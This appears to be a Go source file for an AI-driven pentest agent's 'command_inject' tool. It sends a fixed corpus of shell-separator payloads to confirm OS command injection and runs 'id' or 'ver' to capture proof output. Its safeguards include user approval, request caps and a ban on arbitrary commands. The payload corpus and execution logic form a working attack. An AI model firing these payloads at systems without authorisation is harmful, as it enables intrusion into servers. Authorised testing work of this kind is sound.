package tools

// command_inject — konfirmasi OS command injection + output recon bounded (T2).
//
// EKSPLOITASI NATIVE, BOUNDED (DESIGN/SECURITY.md §8):
//   - RiskLevel=high → gate manifest M-A (persetujuan user per task).
//   - Korpus separator + perintah DIBANGUN tool. Perintah yang dieksekusi
//     HANYA tiga recon tetap: `id`, `ver` (dan pasangan echo marker).
//     TIDAK ADA relay perintah arbitrer dari model — bukan commix.
//   - Konfirmasi: `echo <canary>` lewat separator; hit hanya bila canary
//     muncul TANPA bentuk `echo <canary>` mentah — refleksi/cache memuat
//     perintahnya, eksekusi shell menghilangkannya.
//   - Output diambil marker-delimited (`echo M;id;echo M`) dan dipotong
//     2 KB + disanitasi; cap request keras per target.

import (
	"context"
	"errors"
	"fmt"
	"path/filepath"
	"strings"
	"time"

	"agent1337/internal/registry"
)

const (
	// cmdInjectMaxReqPerTarget: biaya satu pass penuh kasus terburuk:
	//
	//	baseline per param   exploitMaxParams x 1      = 8
	//	confirm              8 param x 8 separator     = 64
	//	ekstraksi output     unix + windows attempt    = 2
	//	-----------------------------------------------
	//	total                                          = 74
	//
	// Cap 80 menyisakan ruang kepala; TestCommandInjectCapCoversFullPass
	// menjaga sinkronnya. Cap membatasi TRAFIK, bukan memotong check.
	cmdInjectMaxReqPerTarget = 80
	cmdInjectMaxOutput       = 2048
	cmdInjectPreviewLen      = 500
)

// cmdSep satu teknik separator command injection. %s = canary/marker.
// extractUnix/extractWin menghasilkan bentuk "echo M <sep> id <sep> echo M"
// yang outputnya bisa diekstrak marker-delimited. unix/windows menandai
// sistem tempat separator ini bekerja (mode os memfilter, bukan mengindeks).
type cmdSep struct {
	label       string
	confirm     string
	extractUnix string
	extractWin  string
	unix        bool
	windows     bool
}

// cmdSeps urutan tetap (determinisme): separator shell paling umum dulu,
// substitusi belakangan. Semua entri punya bentuk ekstraksi unix dan/atau
// windows.
var cmdSeps = []cmdSep{
	{label: ";", confirm: "1;echo %s", extractUnix: "1;echo %s;id;echo %s", unix: true},
	{label: "&&", confirm: "1&&echo %s", extractUnix: "1&&echo %s&&id&&echo %s", extractWin: "1&&echo %s&&ver&&echo %s", unix: true, windows: true},
	{label: "|", confirm: "1|echo %s", extractUnix: "1|echo %s|id|echo %s", extractWin: "1|echo %s|ver|echo %s", unix: true, windows: true},
	{label: "&", confirm: "1&echo %s", extractUnix: "1&echo %s&id&echo %s", extractWin: "1&echo %s&ver&echo %s", unix: true, windows: true},
	{label: "$()", confirm: "$(echo %s)", extractUnix: "$(echo %s;id;echo %s)", unix: true},
	{label: "backtick", confirm: "`echo %s`", extractUnix: "`echo %s;id;echo %s`", unix: true},
	{label: "newline", confirm: "1\necho %s", extractUnix: "1\necho %s\nid\necho %s", unix: true},
	{label: "||", confirm: "1||echo %s", extractUnix: "1||echo %s;id;echo %s", extractWin: "1||echo %s&ver&echo %s", unix: true, windows: true},
}

// cmdSepsFor memfilter korpus sesuai mode os.
func cmdSepsFor(mode string) []cmdSep {
	var out []cmdSep
	for _, s := range cmdSeps {
		if (mode == "unix" && s.unix) || (mode == "windows" && s.windows) ||
			(mode != "unix" && mode != "windows" && (s.unix || s.windows)) {
			out = append(out, s)
		}
	}
	return out
}

// CommandInject membuat tool `command_inject`.
func CommandInject() *registry.Tool {
	return &registry.Tool{
		Name:        "command_inject",
		Version:     "1.0.0",
		Category:    "web",
		Kind:        registry.KindScanner,
		RiskLevel:   registry.RiskHigh,
		InputKind:   registry.InputNetwork,
		MitreID:     "T1190",
		MitreName:   "Exploit Public-Facing Application",
		ChainStates: []string{"confirmed", "cmd_output"},
		MaxTargets:  exploitMaxTargets,
		Description: "Confirm OS command injection on user-approved URLs with a fixed tool-built separator corpus (; && | & $() backticks newline ||, plus Windows &) and a random echo canary, then run exactly three fixed recon commands (id / ver) with marker-delimited output capture (2 KB cap, sanitized). No arbitrary command relay; hard request cap per target. Requires user approval.",
		Params: []registry.Param{
			{Name: "targets", Type: registry.ParamURL, Required: true,
				Description: "Target URL(s), http(s)://host/path?param=value (user-defined targets only); may reference a previous task with task:<task_id>"},
			{Name: "params", Type: registry.ParamString, Default: "",
				Description: "Comma-separated injection points (query parameter names) to focus on; names not present in the URL are added as new query params. Default: every query param in the URL (max 8)"},
			{Name: "os", Type: registry.ParamEnum, Enum: []string{"auto", "unix", "windows"}, Default: "auto",
				Description: "Which separator corpus to try: auto (both), unix only, or windows only"},
			{Name: "timeout_ms", Type: registry.ParamInt, Default: int64(8000), Min: i64(500), Max: i64(30000),
				Description: "Per-request timeout in milliseconds"},
		},
		Run: runCommandInject,
	}
}

// cmdInjectResult satu baris artifact command_inject.jsonl.
type cmdInjectResult struct {
	Target    string `json:"target"`
	Param     string `json:"param,omitempty"`
	Separator string `json:"separator,omitempty"`
	OS        string `json:"os,omitempty"`
	Command   string `json:"command,omitempty"`
	Output    string `json:"output,omitempty"`
	Evidence  string `json:"evidence,omitempty"`
	Requests  int    `json:"requests"`
	Note      string `json:"note,omitempty"`
}

type cmdInjectOutcome struct {
	result   cmdInjectResult
	rows     []registry.Row
	counters map[string]int64
}

func runCommandInject(ctx context.Context, in registry.Input, ev registry.Emitter) (registry.Output, error) {
	urls, err := exploitTargets(in.Params, ev)
	if err != nil {
		return registry.Output{}, err
	}
	if len(urls) == 0 {
		return registry.Output{}, fmt.Errorf("targets kosong")
	}
	osMode := strings.ToLower(strParam(in.Params, "os", "auto"))
	switch osMode {
	case "auto", "unix", "windows":
	default:
		return registry.Output{}, fmt.Errorf("os %q tidak dikenal (auto,unix,windows)", osMode)
	}
	focus := exploitFocusParams(strParam(in.Params, "params", ""))

	client := newExploitClient()
	timeoutMs := intParam(in.Params, "timeout_ms", 8000)
	if timeoutMs < 500 {
		timeoutMs = 500
	}
	if timeoutMs > 30000 {
		timeoutMs = 30000
	}
	client.h.Timeout = time.Duration(timeoutMs) * time.Millisecond

	counters := map[string]int64{}
	var results []cmdInjectResult
	var samples []string
	for i, target := range urls {
		if err := ctx.Err(); err != nil {
			return registry.Output{}, fmt.Errorf("dibatalkan")
		}
		ev.Progress(int64(i), int64(len(urls)))
		oc := cmdInjectOne(ctx, client, target, focus, osMode)
		for k, v := range oc.counters {
			counters[k] += v
			ev.Counter(k, v)
		}
		for _, r := range oc.rows {
			ev.Row(r)
		}
		results = append(results, oc.result)
		if oc.result.Separator != "" && len(samples) < 20 {
			samples = append(samples, fmt.Sprintf("confirmed cmd-inject @ %s (param=%s separator=%s os=%s)",
				oc.result.Target, oc.result.Param, oc.result.Separator, oc.result.OS))
		}
		if oc.result.Output != "" && len(samples) < 20 {
			samples = append(samples, fmt.Sprintf("output %q @ %s", oc.result.Output, oc.result.Target))
		}
	}
	ev.Progress(1, 1)

	if len(samples) == 0 {
		samples = append(samples, "tidak ada command injection yang terkonfirmasi")
	}

	notes := []string{
		"Eksploitasi BOUNDED: separator + perintah dibangun tool; perintah eksekusi HANYA recon tetap (id / ver) — tidak ada relay perintah dari model",
		fmt.Sprintf("cap keras %d request/target, %d target", cmdInjectMaxReqPerTarget, exploitMaxTargets),
		"konfirmasi: canary echo acak per run harus muncul TANPA bentuk `echo <canary>` mentah — refleksi/cache tidak lolos",
		fmt.Sprintf("output diambil marker-delimited, dipotong %d byte (preview %d karakter)", cmdInjectMaxOutput, cmdInjectPreviewLen),
	}

	var artifacts []registry.ArtifactRef
	if in.Workdir != "" {
		path := filepath.Join(in.Workdir, "command_inject.jsonl")
		if err := writeJSONL(path, results); err != nil {
			ev.Log("warn", "gagal menulis command_inject.jsonl: "+err.Error())
		} else {
			artifacts = append(artifacts, exploitArtifactRef(in.Workdir, "command_inject.jsonl", len(results)))
		}
	}

	return registry.Output{
		Summary: registry.SummarySpec{
			Tool: "command_inject", Status: "ok",
			Counters: counters,
			Samples:  samples,
			Notes:    notes,
		},
		Artifacts: artifacts,
	}, nil
}

func cmdInjectOne(ctx context.Context, c *vulnClient, target string, focus []string, osMode string) cmdInjectOutcome {
	oc := cmdInjectOutcome{counters: map[string]int64{}}
	oc.result = cmdInjectResult{Target: target}
	used := 0
	finish := func() cmdInjectOutcome {
		oc.result.Requests = used
		return oc
	}
	fail := func(msg string) cmdInjectOutcome {
		oc.result.Note = msg
		oc.counters["errors"]++
		oc.rows = append(oc.rows, registry.Row{Target: target, State: "error", Detail: sanitizeDetail(msg)})
		return finish()
	}

	params := exploitParamNames(target)
	if len(focus) > 0 {
		params = focus
	}
	if len(params) == 0 {
		oc.counters["skipped_no_params"]++
		oc.result.Note = "tidak ada query param di URL — sebutkan `params` untuk menargetkan nama param"
		return finish()
	}

	// Baseline per param (nilai jinak "1"): cek liveness + bukti server
	// tidak meng-echo canary lama. Canary acak per run, jadi halaman
	// statis tidak mungkin memuatnya — gerbang anti-FP yang sebenarnya
	// adalah cmdEchoReflected (bentuk perintah mentah).
	baselines := map[string]string{}
	failed := 0
	for _, p := range params {
		_, _, body, err := exploitFetch(ctx, c, injectParam(target, p, "1"), &used, cmdInjectMaxReqPerTarget)
		if errors.Is(err, errExploitBudget) {
			break
		}
		if err != nil {
			failed++
			continue
		}
		baselines[p] = body
	}
	if len(baselines) == 0 {
		return fail("baseline tidak dapat diambil untuk semua param (target mati/timeout?)")
	}
	if failed > 0 {
		oc.counters["baseline_errors"] += int64(failed)
		oc.result.Note = fmt.Sprintf("%d dari %d baseline gagal diambil — param itu dilewati", failed, len(params))
	}

	canary := exploitCanary()
	seps := cmdSepsFor(osMode)

	confirmed := false
	var hit cmdSep
	var hitParam, confirmURL, evidence string
	for _, p := range params {
		if _, ok := baselines[p]; !ok {
			continue
		}
		for _, sep := range seps {
			payload := strings.ReplaceAll(sep.confirm, "%s", canary)
			u := injectParam(target, p, payload)
			_, _, body, err := exploitFetch(ctx, c, u, &used, cmdInjectMaxReqPerTarget)
			if errors.Is(err, errExploitBudget) {
				break
			}
			if err != nil {
				continue
			}
			if !strings.Contains(body, canary) {
				continue
			}
			// Gerbang anti-refleksi: bentuk perintah mentah juga muncul →
			// yang terlihat adalah echo halaman, bukan output shell.
			if cmdEchoReflected(body, canary) {
				continue
			}
			confirmed, hit, hitParam, confirmURL = true, sep, p, u
			evidence = fmt.Sprintf("output `echo` dari separator %q muncul di respons tanpa perintah mentahnya — shell dieksekusi", sep.label)
			break
		}
		if confirmed {
			break
		}
	}

	if confirmed {
		oc.result.Param = hitParam
		oc.result.Separator = hit.label
		oc.result.Evidence = evidence
		oc.counters["confirmed"]++
		oc.rows = append(oc.rows, registry.Row{
			Target: confirmURL, State: "confirmed",
			Detail: sanitizeDetail(fmt.Sprintf("command injection via separator %q di param %q — %s", hit.label, hitParam, evidence)),
			Extra:  extraJSON(map[string]any{"param": hitParam, "separator": hit.label}),
		})

		// Ekstraksi output: coba unix (id) lalu windows (ver) — bounded 2,
		// difilter oleh mode os yang dipilih user.
		marker := "~~" + exploitToken() + "~~"
		if out, osName, cmd, note, exhausted := cmdExtractOutput(ctx, c, target, hitParam, hit, marker, osMode, &used); exhausted {
			if oc.result.Note == "" {
				oc.result.Note = "ekstraksi output terpotong: anggaran request habis"
			}
		} else if out != "" {
			oc.result.OS = osName
			oc.result.Command = cmd
			oc.result.Output = out
			oc.counters["cmd_output"]++
			oc.rows = append(oc.rows, registry.Row{
				Target: confirmURL, State: "cmd_output",
				Detail: sanitizeDetail(fmt.Sprintf("output `%s` (%s): %s", cmd, osName, out)),
				Extra:  extraJSON(map[string]any{"os": osName, "command": cmd, "output": exploitPrintable(out, cmdInjectPreviewLen)}),
			})
		} else if note != "" && oc.result.Note == "" {
			oc.result.Note = note
		}
	}
	return finish()
}

// cmdExtractOutput menjalankan template ekstraksi marker-delimited dan
// memverifikasi signature output perintah recon. Bounded: unix lalu windows,
// difilter mode os.
func cmdExtractOutput(ctx context.Context, c *vulnClient, target, param string, sep cmdSep, marker, osMode string, used *int) (string, string, string, string, bool) {
	type attempt struct {
		tmpl, os, cmd string
		sig           func(string) bool
	}
	var attempts []attempt
	if sep.extractUnix != "" && osMode != "windows" {
		attempts = append(attempts, attempt{sep.extractUnix, "unix", "id", cmdHasIDOutput})
	}
	if sep.extractWin != "" && osMode != "unix" {
		attempts = append(attempts, attempt{sep.extractWin, "windows", "ver", cmdHasVerOutput})
	}
	for _, a := range attempts {
		payload := strings.ReplaceAll(a.tmpl, "%s", marker)
		u := injectParam(target, param, payload)
		_, _, body, err := exploitFetch(ctx, c, u, used, cmdInjectMaxReqPerTarget)
		if errors.Is(err, errExploitBudget) {
			return "", "", "", "", true
		}
		if err != nil {
			continue
		}
		out, ok := markerExtract(body, marker, marker, cmdInjectMaxOutput)
		if !ok {
			continue
		}
		out = exploitPrintable(out, cmdInjectMaxOutput)
		if !a.sig(out) {
			continue
		}
		return strings.TrimSpace(out), a.os, a.cmd, "", false
	}
	return "", "", "", "output perintah recon tidak terverifikasi (server mengeksekusi echo tapi id/ver tidak menghasilkan signature)", false
}

// cmdEchoReflected: respons memuat perintah `echo <canary>` mentah —
// refleksi, bukan eksekusi. Varian spasi/plus/encoded diperiksa karena
// halaman error sering meng-echo nilai setelah normalisasi.
func cmdEchoReflected(body, canary string) bool {
	for _, form := range []string{
		"echo " + canary, "echo" + canary,
		"echo%20" + canary, "echo+" + canary,
	} {
		if strings.Contains(body, form) {
			return true
		}
	}
	return false
}

func cmdHasIDOutput(s string) bool {
	return strings.Contains(s, "uid=") && strings.Contains(s, "gid=")
}

func cmdHasVerOutput(s string) bool {
	return strings.Contains(strings.ToLower(s), "microsoft windows [version")
}
